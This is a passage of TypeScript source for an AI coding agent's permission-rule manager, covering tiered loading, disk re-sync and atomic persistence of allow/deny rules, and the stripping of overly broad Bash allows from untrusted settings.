      const canonical = permissionRuleValueToString({ toolName: r.tool, ruleContent: pattern });
      const verdict = validatePermissionRule(canonical);
      if (!verdict.valid) {
        return { warning: `Invalid permission rule "${canonical}" was skipped: ${formatPermissionRuleError(verdict)}` };
      }
      // Honor a per-rule `source` tag when the file bundles rules from several
      // origins (a managed/flag file); a bogus tag falls back to the loader tier.
      return {
        rule: {
          tool: r.tool,
          pattern,
          action: r.action as PermissionRule['action'],
          reason: typeof r.reason === 'string' ? r.reason : undefined,
          paramPattern,
          source: coercePermissionRuleSource(r.source) ?? source,
        },
      };
    }
    // A user who typos a rule gets told WHICH rule was dropped, not a silent no-op.
    return { warning: `Invalid permission rule ${JSON.stringify(rule)} was skipped` };
  }

  /**
   * Load permission rules from ALL persisted tiers and merge them with documented
   * precedence: most-specific first so check()'s first-match allow/ask wins for
   * localSettings over projectSettings over userSettings (deny stays
   * order-independent). Each loaded rule is tagged with its `source` tier. Returns
   * collected warnings. Mirrors the reference's destination-tiered rule merge.
   */
  loadTieredRules(cwd: string, options: { projectMayAllow?: boolean } = {}): string[] {
    const warnings: string[] = [];
    // Managed/enterprise (policySettings) is the highest-precedence tier and may
    // engage the managed-rules-only lockdown. Load it FIRST; if lockdown engages,
    // no other tier is consulted (only managed rules are honored).
    warnings.push(...this.loadManagedPermissions());
    if (this._managedRulesOnly) return warnings;
    // Precedence (highest first): local → project → user. Push highest first so
    // first-match evaluation prefers the more-specific tier.
    const tiers: PermissionUpdateDestination[] = ['localSettings', 'projectSettings', 'userSettings'];
    // Re-derive the `useAutoModeDuringPlan` preference fresh from disk on every (re)load
    // so a mid-session settings edit toggling it is picked up by the following
    // transitionPlanAutoMode reconciliation. Highest-precedence (first-defined) tier
    // wins — a local override beats project beats user. Parity: the reference's
    // getUseAutoModeDuringPlan() reading merged settings.
    this._useAutoModeDuringPlan = false;
    let autoModeDuringPlanResolved = false;
    for (const tier of tiers) {
      const filePath = permissionDestinationPath(cwd, tier);
      if (!filePath || !fs.existsSync(filePath)) continue;
      try {
        const data = JSON.parse(fs.readFileSync(filePath, 'utf-8'));
        if (!autoModeDuringPlanResolved && data && typeof data === 'object' &&
            typeof (data as Record<string, unknown>).useAutoModeDuringPlan === 'boolean') {
          this._useAutoModeDuringPlan = (data as Record<string, unknown>).useAutoModeDuringPlan as boolean;
          autoModeDuringPlanResolved = true;
        }
        if (Array.isArray(data.rules)) {
          for (const rule of data.rules) {
            const { rule: coerced, warning } = this._coerceRule(rule, tier);
            // A committed file may always restrict; it grants only in a folder the user trusts.
            if (coerced?.action === 'allow' && tier === 'projectSettings' && !options.projectMayAllow) {
              warnings.push(`${tier}: an allow rule was ignored because this folder is not trusted`);
            } else if (coerced) this.rules.push(coerced);
            else if (warning) warnings.push(`${tier}: ${warning}`);
          }
        }
      } catch {
        warnings.push(`${tier}: settings file could not be parsed and was ignored`);
      }
    }
    // Re-screen the merged tiers for dangerous breadth so a disk edit (a committed
    // project file, a settings-change re-sync via syncRulesFromDisk) cannot silently
    // (re-)grant a blanket `Bash` / `Bash(*)` allow into the live context. Mirrors
    // the reference's applySettingsChange re-running removeDangerousPermissions after every
    // disk sync (applySettingsChange.ts L50-59).
    for (const r of this.stripOverlyBroadBashAllowRules()) {
      warnings.push(`Stripped overly-broad bash allow rule from untrusted settings: ${describeRule(r)}`);
    }
    return warnings;
  }

  /**
   * Re-sync the live rule set from disk after an on-disk settings change, mirroring
   * the reference's `loadAllPermissionRulesFromDisk` + `syncPermissionRulesFromDisk`
   * (applySettingsChange.ts L37-48): drop every rule that ORIGINATED from a persisted
   * tier (`policySettings`/`localSettings`/`projectSettings`/`userSettings`), reset
   * the managed-rules-only lockdown so a removed policy file no longer locks down,
   * then reload all tiers fresh via {@link loadTieredRules}. In-memory sources
   * (`session`, `cliArg`, `flagSettings`, `command`) — runtime grants a user made
   * this session — are PRESERVED, so a mid-session reload neither duplicates
   * disk rules (repeated syncs are idempotent) nor wipes session grants. The policy
   * memo is cleared so the new allow/deny rules take effect on the very next check
   * instead of serving a stale ≤5s-TTL verdict. Returns collected warnings.
   *
   * This is what makes a mid-session edit to on-disk permission rules (an admin
   * adding a `deny`, a user widening `allow`) apply to the RUNNING session without a
   * restart. Safe to call repeatedly from a settings-change watcher.
   */
  syncRulesFromDisk(cwd: string, options: { projectMayAllow?: boolean } = {}): string[] {
    const DISK_TIERS: ReadonlySet<PermissionRuleSource> = new Set<PermissionRuleSource>([
      'policySettings', 'localSettings', 'projectSettings', 'userSettings',
    ]);
    this.rules = this.rules.filter(r => r.source === undefined || !DISK_TIERS.has(r.source));
    // A managed lockdown is re-derived from disk on reload; clearing it first lets a
    // now-removed policy file release the lockdown instead of leaving it latched on.
    this._managedRulesOnly = false;
    const warnings = this.loadTieredRules(cwd, options);
    // Reconcile plan/auto-mode state against the just-reloaded settings: a mid-plan
    // toggle of `useAutoModeDuringPlan` strips/restores dangerous rules and flips the
    // realized auto state immediately, and a still-active auto mode re-strips the disk
    // rules that the reload re-added. Parity: the reference's applySettingsChange running
    // transitionPlanAutoMode(newContext) after syncPermissionRulesFromDisk
    // (applySettingsChange.ts:L68).
    this.transitionPlanAutoMode();
    this._memo?.clear();
    return warnings;
  }

  /**
   * Persist the rules whose `source` matches `destination` to that tier's file
   * (in-memory tiers session/cliArg are a no-op). Returns {ok,error}; a persist
   * failure is surfaced, never silently lost (see {@link saveRules}).
   */
  saveRulesToDestination(cwd: string, destination: PermissionUpdateDestination): { ok: boolean; error?: string } {
    if (this._managedRulesOnly) {
      return { ok: false, error: 'managed-rules-only lockdown: permission rules are controlled by policy and cannot be persisted' };
    }
    const filePath = permissionDestinationPath(cwd, destination);
    if (!filePath) return { ok: true }; // session / cliArg are in-memory only
    try {
      const rules = this.rules.filter(r => r.source === destination);
      // Crash-safe, owner-only persist (temp + fsync + atomic rename, mode 0o600)
      // via the ONE canonical atomic writer — a crash / ENOSPC mid-write can never
      // leave a truncated permissions file that loadRules then silently discards,
      // and the file (which can hold deny patterns describing the project) is not
      // world-readable. Mirrors the reference's writeFileSyncAndFlush_DEPRECATED + 0o600.
      atomicWriteFileSync(filePath, JSON.stringify({ rules }, null, 2) + '\n', { mode: OWNER_ONLY_FILE_MODE });
      this.traceMutation(`Persisting ${rules.length} rule(s) to destination '${destination}': ${filePath}`);
      // The project-LOCAL destination is advertised to the user as "gitignored —
      // not shared with collaborators" (permission-save-destinations.ts). Make good
      // on that promise by actually adding the local file to the global gitignore,
      // exactly as the reference does on a `localSettings` write (settings.ts L508-514).
      // Best-effort + swallowed inside the helper: a gitignore write must never turn
      // a successful rule-persist into a failure.
      if (destination === 'localSettings') {
        const added = addFileGlobRuleToGitignore(path.basename(filePath), cwd);
        if (added) this.traceMutation(`Added **/${path.basename(filePath)} to the global gitignore for the project-local permissions file`);
      }
      return { ok: true };
    } catch (e) {
      return { ok: false, error: e instanceof Error ? e.message : String(e) };
    }
  }

  /**
   * Persist the current rules to `.ami/permissions.json`. Returns a success/error
   * signal so callers can surface a write failure instead of silently losing a
   * "don't ask again" rule (a read-only `.ami/`, a full disk, or a permission
   * error must not look like success). Mirrors the reference's addPermissionRulesToSettings
   * try/catch + boolean-return behavior (permissionsLoader.ts L258-295).
   */
  saveRules(cwd: string): { ok: boolean; error?: string } {
    if (this._managedRulesOnly) {
      return { ok: false, error: 'managed-rules-only lockdown: permission rules are controlled by policy and cannot be persisted' };
    }
    try {
      const filePath = path.join(cwd, '.ami', 'permissions.json');
      // Spread preserved unknown keys FIRST so the canonical mode/rules always win,
      // while a user's (or a future version's) extra keys survive the round-trip.
      // Persist the source-tracked additional read directories (parity: the reference's
      // `permissions.additionalDirectories`): only the PERSISTABLE tiers are written
      // — an ephemeral `session`/`cliArg` grant (`/add-dir`, `--context-file`) stays
      // in-memory and is dropped on exit, exactly as before. De-duped + order-stable.
      const additionalDirectories = this.persistableReadRoots();
      const data: Record<string, unknown> = { ...this._extraPersistedKeys, mode: this.mode, rules: this.rules };
      if (additionalDirectories.length > 0) data.additionalDirectories = additionalDirectories;
      else delete data.additionalDirectories;
      // Crash-safe, owner-only persist (temp + fsync + atomic rename, mode 0o600):
      // a half-written permissions.json would be silently dropped by loadRules'
      // catch, wiping every "don't ask again" rule, and the file is not left
      // world-readable. Uses the ONE canonical atomic writer (utils/fs-atomic),
      // which also creates `.ami/` 0o700 — no separate mkdir needed.
      atomicWriteFileSync(filePath, JSON.stringify(data, null, 2) + '\n', { mode: OWNER_ONLY_FILE_MODE });
      this.traceMutation(`Persisting ${this.rules.length} rule(s) + mode '${this.mode}' to ${filePath}`);
      return { ok: true };
    } catch (e) {
      return { ok: false, error: e instanceof Error ? e.message : String(e) };
    }
  }

  // -------------------------------------------------------------------------
  // Policy memo (permission cache)
  // -------------------------------------------------------------------------

  private _memo: PolicyMemo | null = null;

  enableMemo(ttlMs?: number): void {
    this._memo = new PolicyMemo(ttlMs);
  }

  disableMemo(): void {
    this._memo = null;
  }

  getMemo(): PolicyMemo | null {
    return this._memo;
  }

  private _hashInput(input: Record<string, unknown>): string {
    const str = JSON.stringify(input);
    let hash = 0;
    for (let i = 0; i < str.length; i++) {
      hash = ((hash << 5) - hash + str.charCodeAt(i)) | 0;
    }
    return hash.toString(36);
  }

  // -------------------------------------------------------------------------
  // Internal helpers
  // -------------------------------------------------------------------------

  /**
   * Convert tool input into a flat string for pattern matching.
   */
  private inputToString(toolName: string, input: Record<string, unknown>): string {
    if (typeof input.command === 'string') return input.command;
    if (typeof input.file_path === 'string') return input.file_path;
    return JSON.stringify(input);
  }
}
export { resetSessionStableBaseRealpathCache } from './permissions-guards-and-suggestions';
